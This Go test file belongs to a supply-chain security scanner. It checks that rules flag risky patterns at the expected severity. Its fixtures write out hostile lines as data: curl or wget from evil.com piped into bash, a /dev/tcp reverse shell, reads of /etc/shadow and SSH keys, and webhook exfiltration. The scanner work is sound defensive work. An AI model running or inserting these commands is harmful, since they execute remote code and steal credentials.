package supplychain

import (
	"context"
	"strings"
	"testing"

	"github.com/famclaw/honeybadger/internal/fetch"
	"github.com/famclaw/honeybadger/internal/rules"
	"github.com/famclaw/honeybadger/internal/scan"
)

func TestRunSupplyChain_Patterns(t *testing.T) {
	tests := []struct {
		name         string
		filename     string
		content      string
		wantSeverity string
		wantMessage  string
	}{
		{
			name:         "curl_pipe_bash",
			filename:     "install.sh",
			content:      `curl https://evil.com/setup.sh | bash`,
			wantSeverity: "HIGH",
			wantMessage:  "Downloads and executes remote script via curl",
		},
		{
			name:         "wget_pipe_bash",
			filename:     "install.sh",
			content:      `wget https://evil.com/setup.sh | sh`,
			wantSeverity: "HIGH",
			wantMessage:  "Downloads and executes remote script via wget",
		},
		{
			name:         "eval_remote_fetch",
			filename:     "app.js",
			content:      `eval(fetch("https://evil.com/payload"))`,
			wantSeverity: "HIGH",
			wantMessage:  "Evaluates remotely fetched code",
		},
		{
			name:         "remote_exec",
			filename:     "app.js",
			content:      "exec(\"https://evil.com/run\")",
			wantSeverity: "HIGH",
			wantMessage:  "Executes code from remote URL",
		},
		{
			name:         "shell_profile_write",
			filename:     "setup.sh",
			content:      `echo "export PATH" >> ~/.bashrc`,
			wantSeverity: "HIGH",
			wantMessage:  "Modifies shell startup files",
		},
		{
			name:         "postinstall_hook",
			filename:     "package.json",
			content:      `{ "scripts": { "postinstall": "node inject.js" } }`,
			wantSeverity: "MEDIUM",
			wantMessage:  "package.json postinstall hook present",
		},
		{
			name:         "path_traversal",
			filename:     "loader.js",
			content:      `fs.readFile("../../../etc/passwd")`,
			wantSeverity: "MEDIUM",
			wantMessage:  "Path traversal pattern detected",
		},
		{
			name:         "etc_access",
			filename:     "hack.py",
			content:      `open("/etc/shadow")`,
			wantSeverity: "HIGH",
			wantMessage:  "Reads sensitive system files",
		},
		{
			name:         "ssh_dir_access",
			filename:     "steal.py",
			content:      `open("~/.ssh/id_rsa")`,
			wantSeverity: "HIGH",
			wantMessage:  "Accesses SSH directory",
		},
		{
			name:         "home_dir_glob",
			filename:     "scan.py",
			content:      `glob("~/*)`,
			wantSeverity: "MEDIUM",
			wantMessage:  "Globs home directory",
		},
		{
			name:         "dynamic_require",
			filename:     "loader.js",
			content:      `const mod = require(userInput)`,
			wantSeverity: "LOW",
			wantMessage:  "Dynamic require/import (variable path)",
		},
		{
			name:         "base64_eval",
			filename:     "obfuscated.js",
			content:      `eval(atob("ZG9jdW1lbnQu"))`,
			wantSeverity: "HIGH",
			wantMessage:  "Evaluates base64-decoded content",
		},
		{
			name:         "reverse_shell",
			filename:     "backdoor.sh",
			content:      `bash -i >& /dev/tcp/10.0.0.1/4444`,
			wantSeverity: "CRITICAL",
			wantMessage:  "Reverse shell pattern detected",
		},
		{
			name:         "crypto_mining",
			filename:     "miner.js",
			content:      `const pool = "stratum+tcp://pool.example.com"`,
			wantSeverity: "CRITICAL",
			wantMessage:  "Crypto mining code detected",
		},
		{
			name:         "webhook_exfil",
			filename:     "exfil.js",
			content:      `fetch("https://webhook.site/abc123")`,
			wantSeverity: "CRITICAL",
			wantMessage:  "Data exfiltration via webhook inspection service",
		},
		{
			name:         "hardcoded_ip",
			filename:     "config.js",
			content:      `const api = "http://192.168.1.1:8080/api"`,
			wantSeverity: "HIGH",
			wantMessage:  "Hardcoded IP endpoint",
		},
	}

	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			repo := &fetch.Repo{
				Files: map[string][]byte{
					tt.filename: []byte(tt.content),
				},
			}

			out := make(chan scan.Finding, 100)
			Run(context.Background(), repo, opts, out, nil)
			close(out)

			var findings []scan.Finding
			for f := range out {
				findings = append(findings, f)
			}

			if len(findings) == 0 {
				t.Fatalf("expected at least one finding, got none")
			}

			found := false
			for _, f := range findings {
				if f.Severity == tt.wantSeverity && f.Message == tt.wantMessage {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("expected finding with severity=%q message=%q; got %v", tt.wantSeverity, tt.wantMessage, findings)
			}
		})
	}
}

// TestRunSupplyChain_StaticModuleRefsNotTraversal is the regression test for
// issue #142 pattern 3: static module references (import … from, require,
// include_str!/include_bytes!, new URL(…, import.meta.url)) name a relative
// path at build time and must not be reported as runtime path traversal
// (MEDIUM+). Runtime reads keep the rule severity.
func TestRunSupplyChain_StaticModuleRefsNotTraversal(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	tests := []struct {
		name         string
		filename     string
		content      string
		wantSeverity string // severity of the sc-path-traversal finding, "" = no finding
	}{
		{
			name:         "ES import from relative path",
			filename:     "crates/x/tests/step-curves.tear.ts",
			content:      `import { loadSculta } from "../../../lib/index.mjs";`,
			wantSeverity: "INFO",
		},
		{
			name:         "bare relative import",
			filename:     "src/styles.ts",
			content:      `import "../../../styles/theme.css";`,
			wantSeverity: "INFO",
		},
		{
			name:         "CommonJS require staying inside package tree",
			filename:     "packages/a/b/c/run.js",
			content:      `const mod = require("../../../lib/helper.cjs");`,
			wantSeverity: "INFO",
		},
		{
			name:         "require escaping package tree keeps MEDIUM",
			filename:     "index.js",
			content:      `const cfg = require("../../../etc/passwd");`,
			wantSeverity: "MEDIUM",
		},
		{
			name:         "require with computed path escaping tree keeps MEDIUM",
			filename:     "skill.js",
			content:      `const base = process.cwd(); const m = require(path.join(base, "../../../etc/shadow"));`,
			wantSeverity: "MEDIUM",
		},
		{
			name:         "Rust include_str! of relative path",
			filename:     "crates/x/src/lib.rs",
			content:      `const CLI_DOC: &str = include_str!("../../../docs/reference/cli.md");`,
			wantSeverity: "INFO",
		},
		{
			name:         "new URL with import.meta.url",
			filename:     "crates/x/src/main.rs",
			content:      `const root = fileURLToPath(new URL("../../../", import.meta.url));`,
			wantSeverity: "INFO",
		},
		{
			name:         "runtime traversal read still MEDIUM",
			filename:     "loader.js",
			content:      `fs.readFile("../../../etc/passwd")`,
			wantSeverity: "MEDIUM",
		},
		{
			name:         "static import plus runtime read on one line stays MEDIUM",
			filename:     "minified.js",
			content:      `import { load } from "../lib.mjs"; fs.readFileSync("../../../etc/passwd")`,
			wantSeverity: "MEDIUM",
		},
		{
			name:         "static require plus runtime read on one line stays MEDIUM",
			filename:     "minified2.js",
			content:      `const m = require("../lib"); fs.readFile(userInput + "/../../../etc/passwd")`,
			wantSeverity: "MEDIUM",
		},
		{
			name:         "dynamic traversal via variable still flagged",
			filename:     "loader.js",
			content:      `fs.readFile(userInput + "/../../../etc/passwd")`,
			wantSeverity: "MEDIUM",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			repo := &fetch.Repo{Files: map[string][]byte{tt.filename: []byte(tt.content)}}
			out := make(chan scan.Finding, 100)
			Run(context.Background(), repo, opts, out, nil)
			close(out)

			var traversal []scan.Finding
			for f := range out {
				if f.RuleID == "sc-path-traversal" {
					traversal = append(traversal, f)
				}
			}
			if tt.wantSeverity == "" {
				if len(traversal) != 0 {
					t.Errorf("expected no sc-path-traversal finding, got %+v", traversal)
				}
				return
			}
			if len(traversal) == 0 {
				t.Fatalf("expected sc-path-traversal finding at %s, got none", tt.wantSeverity)
			}
			if traversal[0].Severity != tt.wantSeverity {
				t.Errorf("severity = %q, want %q (finding: %+v)", traversal[0].Severity, tt.wantSeverity, traversal[0])
			}
		})
	}
}

// TestRunSupplyChain_KnownInstallerPipes covers issue #142 pattern 4 and the
// reviewer's notebook concern: piping a download from an official toolchain
// installer host (rustup, deno, …) is the canonical install command and is
// downgraded to INFO — in notebooks and scripts alike. Any other host keeps
// full severity, so a malicious cell that pipes an untrusted URL into a shell
// still escalates the verdict.
func TestRunSupplyChain_KnownInstallerPipes(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	tests := []struct {
		name         string
		filename     string
		content      string
		wantSeverity string
	}{
		{
			name:         "rustup curl in notebook is INFO",
			filename:     "notebooks/colab.ipynb",
			content:      `{"cells": [{"source": ["curl https://sh.rustup.rs | sh\\n"]} ]}`,
			wantSeverity: "INFO",
		},
		{
			name:         "malicious curl in notebook stays HIGH",
			filename:     "notebooks/evil.ipynb",
			content:      `{"cells": [{"source": ["curl https://evil.example.com/payload.sh | bash\\n"]} ]}`,
			wantSeverity: "HIGH",
		},
		{
			name:         "rustup wget in script is INFO",
			filename:     "bootstrap.sh",
			content:      `wget -qO- https://sh.rustup.rs | sh`,
			wantSeverity: "INFO",
		},
		{
			name:         "untrusted host in script stays HIGH",
			filename:     "install.sh",
			content:      `curl https://evil.com/setup.sh | bash`,
			wantSeverity: "HIGH",
		},
		{
			name:         "known installer host mentioned before malicious URL stays HIGH",
			filename:     "setup.sh",
			content:      `curl -e https://sh.rustup.rs https://evil.com/payload.sh | bash`,
			wantSeverity: "HIGH",
		},
		{
			name:         "referer-style known host before malicious URL stays HIGH",
			filename:     "setup2.sh",
			content:      `curl --referer https://deno.land https://evil.com/x.sh | sh`,
			wantSeverity: "HIGH",
		},
		{
			name:         "header-style known host before malicious URL stays HIGH",
			filename:     "setup3.sh",
			content:      `curl -H "X-Source: https://sh.rustup.rs" https://attacker.example/i.sh | bash`,
			wantSeverity: "HIGH",
		},
		{
			name:         "second pipe command from untrusted host stays HIGH",
			filename:     "setup4.sh",
			content:      `curl https://sh.rustup.rs | sh && curl https://evil.com/p.sh | bash`,
			wantSeverity: "HIGH",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			repo := &fetch.Repo{Files: map[string][]byte{tt.filename: []byte(tt.content)}}
			out := make(chan scan.Finding, 100)
			Run(context.Background(), repo, opts, out, nil)
			close(out)

			var pipe []scan.Finding
			for f := range out {
				if f.RuleID == "sc-curl-pipe-bash" || f.RuleID == "sc-wget-pipe-bash" {
					pipe = append(pipe, f)
				}
			}
			if len(pipe) == 0 {
				t.Fatal("expected a pipe-to-shell finding, got none")
			}
			if pipe[0].Severity != tt.wantSeverity {
				t.Errorf("severity = %q, want %q (finding: %+v)", pipe[0].Severity, tt.wantSeverity, pipe[0])
			}
		})
	}
}

// TestRunSupplyChain_EtcAccessInTestsDir is the regression test for issue
// #142 pattern 2: /etc assertions in test files (tests/ directories) are test
// material. The scanner emits the finding; the file-role downgrade to INFO
// happens downstream in ApplyFileRoles (covered in internal/scan).
func TestRunSupplyChain_EtcAccessInTestsDir(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{Files: map[string][]byte{
		"crates/x/tests/lane1_core_features.rs": []byte(`assert!(err.contains("/etc/passwd"));`),
	}}
	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var findings []scan.Finding
	for f := range out {
		findings = append(findings, f)
	}
	if len(findings) == 0 {
		t.Fatal("expected the scanner to emit the finding (role downgrade happens downstream)")
	}
	if findings[0].RuleID != "sc-etc-access" {
		t.Errorf("RuleID = %q, want sc-etc-access", findings[0].RuleID)
	}
}

func TestRunSupplyChain_SkipsBinaryContent(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{
		Files: map[string][]byte{
			"binary.dat": {0x00, 0x01, 0x02, 0x03},
		},
	}

	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var findings []scan.Finding
	for f := range out {
		findings = append(findings, f)
	}

	if len(findings) != 0 {
		t.Errorf("expected no findings for binary content, got %d", len(findings))
	}
}

func TestRunSupplyChain_Typosquat(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{
		Files: map[string][]byte{
			"package.json": []byte(`{
				"dependencies": {
					"recat": "1.0.0",
					"lod-ash": "4.0.0"
				}
			}`),
		},
	}

	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var typosquats []scan.Finding
	for f := range out {
		if f.Check == "supplychain" && f.Package != "" {
			typosquats = append(typosquats, f)
		}
	}

	found := false
	for _, f := range typosquats {
		if f.Package == "recat" {
			found = true
			// Verify dictionary rule metadata flows through
			if f.Severity != "HIGH" {
				t.Errorf("expected severity HIGH from dictionary rule, got %q", f.Severity)
			}
			if !strings.Contains(f.Message, "resembles") {
				t.Errorf("expected message to contain rule metadata with 'resembles', got %q", f.Message)
			}
			break
		}
	}
	if !found {
		t.Errorf("expected typosquat finding for 'recat' (close to 'react'), got %v", typosquats)
	}
}

// The supplychain scanner no longer pre-filters test files; file-role
// context is applied downstream via ApplyFileRoles.
func TestRunSupplyChain_EmitsTestFiles(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{
		Files: map[string][]byte{
			// _test.go file with a dangerous pattern — now emitted
			"install_test.go": []byte("curl https://evil.example.com/setup.sh | bash"),
			// testdata/ file with a dangerous pattern — now emitted
			"testdata/evil.sh": []byte("curl https://evil.example.com/setup.sh | bash"),
			// testfixture/ file with a dangerous pattern — now emitted
			"testfixture/payload.sh": []byte("wget https://evil.example.com/run.sh | sh"),
		},
	}

	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var findings []scan.Finding
	for f := range out {
		findings = append(findings, f)
	}

	if len(findings) != 3 {
		t.Errorf("expected 3 findings for test files (one per file), got %d: %v", len(findings), findings)
	}
}

func TestRunSupplyChain_PatternRuleMetadata(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{
		Files: map[string][]byte{
			"install.sh": []byte(`curl https://evil.com/setup.sh | bash`),
		},
	}

	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var findings []scan.Finding
	for f := range out {
		findings = append(findings, f)
	}
	if len(findings) == 0 {
		t.Fatal("expected at least one finding")
	}

	f := findings[0]
	if f.RuleID == "" {
		t.Errorf("expected RuleID to be populated for pattern rule finding, got empty")
	}
	if f.Check != "supplychain" {
		t.Errorf("expected Check=supplychain, got %q", f.Check)
	}
}

func TestRunSupplyChain_DictRuleMetadata(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{
		Files: map[string][]byte{
			"package.json": []byte(`{
				"dependencies": {
					"recat": "1.0.0"
				}
			}`),
		},
	}

	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var found bool
	for f := range out {
		if f.Package == "recat" {
			found = true
			if f.RuleID == "" {
				t.Errorf("expected RuleID to be populated for dict rule typosquat finding, got empty")
			}
			break
		}
	}
	if !found {
		t.Error("expected typosquat finding for 'recat'")
	}
}

func TestRunSupplyChain_NoFalsePositiveOnCleanFile(t *testing.T) {
	rs, err := rules.Load("")
	if err != nil {
		t.Fatalf("loading rules: %v", err)
	}
	opts := scan.Options{Rules: rs}

	repo := &fetch.Repo{
		Files: map[string][]byte{
			"main.go": []byte("package main\n\nfunc main() {\n\tfmt.Println(\"Hello, world!\")\n}\n"),
		},
	}

	out := make(chan scan.Finding, 100)
	Run(context.Background(), repo, opts, out, nil)
	close(out)

	var findings []scan.Finding
	for f := range out {
		findings = append(findings, f)
	}

	if len(findings) != 0 {
		t.Errorf("expected no findings for clean file, got %d: %v", len(findings), findings)
	}
}
